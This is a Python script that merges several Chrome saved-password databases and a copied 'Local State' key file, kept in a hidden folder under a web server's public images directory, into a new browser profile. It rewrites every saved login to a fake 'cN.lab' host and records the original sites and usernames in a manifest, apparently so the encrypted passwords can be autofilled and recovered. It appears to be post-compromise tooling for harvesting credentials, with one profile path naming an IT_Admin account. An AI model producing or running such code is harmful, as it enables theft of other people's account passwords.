import sqlite3, os, shutil, json
BASE = r'C:\laragon\www\mch\public\images\passengers\_x'
UD = os.path.join(BASE, 'ud2')
SRC = ['ld_c0.db','ld_c1.db','ld_c2.db','ld_c5.db']
os.makedirs(os.path.join(UD,'Default'), exist_ok=True)
shutil.copy(os.path.join(BASE,'ls_chrome.json'), os.path.join(UD,'Local State'))
pref = r'C:\Users\IT_Admin\AppData\Local\Google\Chrome\User Data\Default\Preferences'
if os.path.exists(pref):
    shutil.copy(pref, os.path.join(UD,'Default','Preferences'))
base_db = os.path.join(BASE,'ld_c1.db')
outdb = os.path.join(UD,'Default','Login Data')
if os.path.exists(outdb): os.remove(outdb)
shutil.copy(base_db, outdb)
o = sqlite3.connect(outdb)
cols = [d[1] for d in o.execute('pragma table_info(logins)').fetchall()]
# read all source rows first
rows_all = []
for f in SRC:
    c = sqlite3.connect(os.path.join(BASE,f))
    ccols = [d[1] for d in c.execute('pragma table_info(logins)').fetchall()]
    use = [x for x in cols if x in ccols and x != 'id']
    rows = c.execute('select %s from logins where length(password_value)>0 and blacklisted_by_user=0 order by id' % ','.join(use)).fetchall()
    for r in rows:
        rows_all.append((f, dict(zip(use, r))))
o.execute('delete from logins')
manifest = []
for i, (f, d) in enumerate(rows_all, 1):
    host = 'c%02d.lab' % i
    orig_url = d['origin_url']; orig_realm = d['signon_realm']
    d['origin_url'] = 'http://%s/login' % host
    d['signon_realm'] = 'http://%s/' % host
    d['action_url'] = 'http://%s/login' % host
    d['username_element'] = 'username'
    d['password_element'] = 'password'
    d['blacklisted_by_user'] = 0
    use = [x for x in cols if x in d]
    q = 'insert into logins (%s) values (%s)' % (','.join(use), ','.join('?'*len(use)))
    o.execute(q, [d[x] for x in use])
    manifest.append({'host': host, 'url': 'http://%s/login'%host, 'src': f,
                     'orig_url': orig_url, 'orig_realm': orig_realm,
                     'username': d['username_value'], 'hexlen': len(d['password_value'])})
o.commit()
print('META', o.execute('select * from meta').fetchall())
print('COUNT', o.execute('select count(*) from logins').fetchone()[0])
o.close()
open(os.path.join(BASE,'manifest.json'),'w').write(json.dumps(manifest, ensure_ascii=False, indent=1))
print('BUILT', len(manifest), 'creds;', os.path.getsize(outdb), 'bytes')
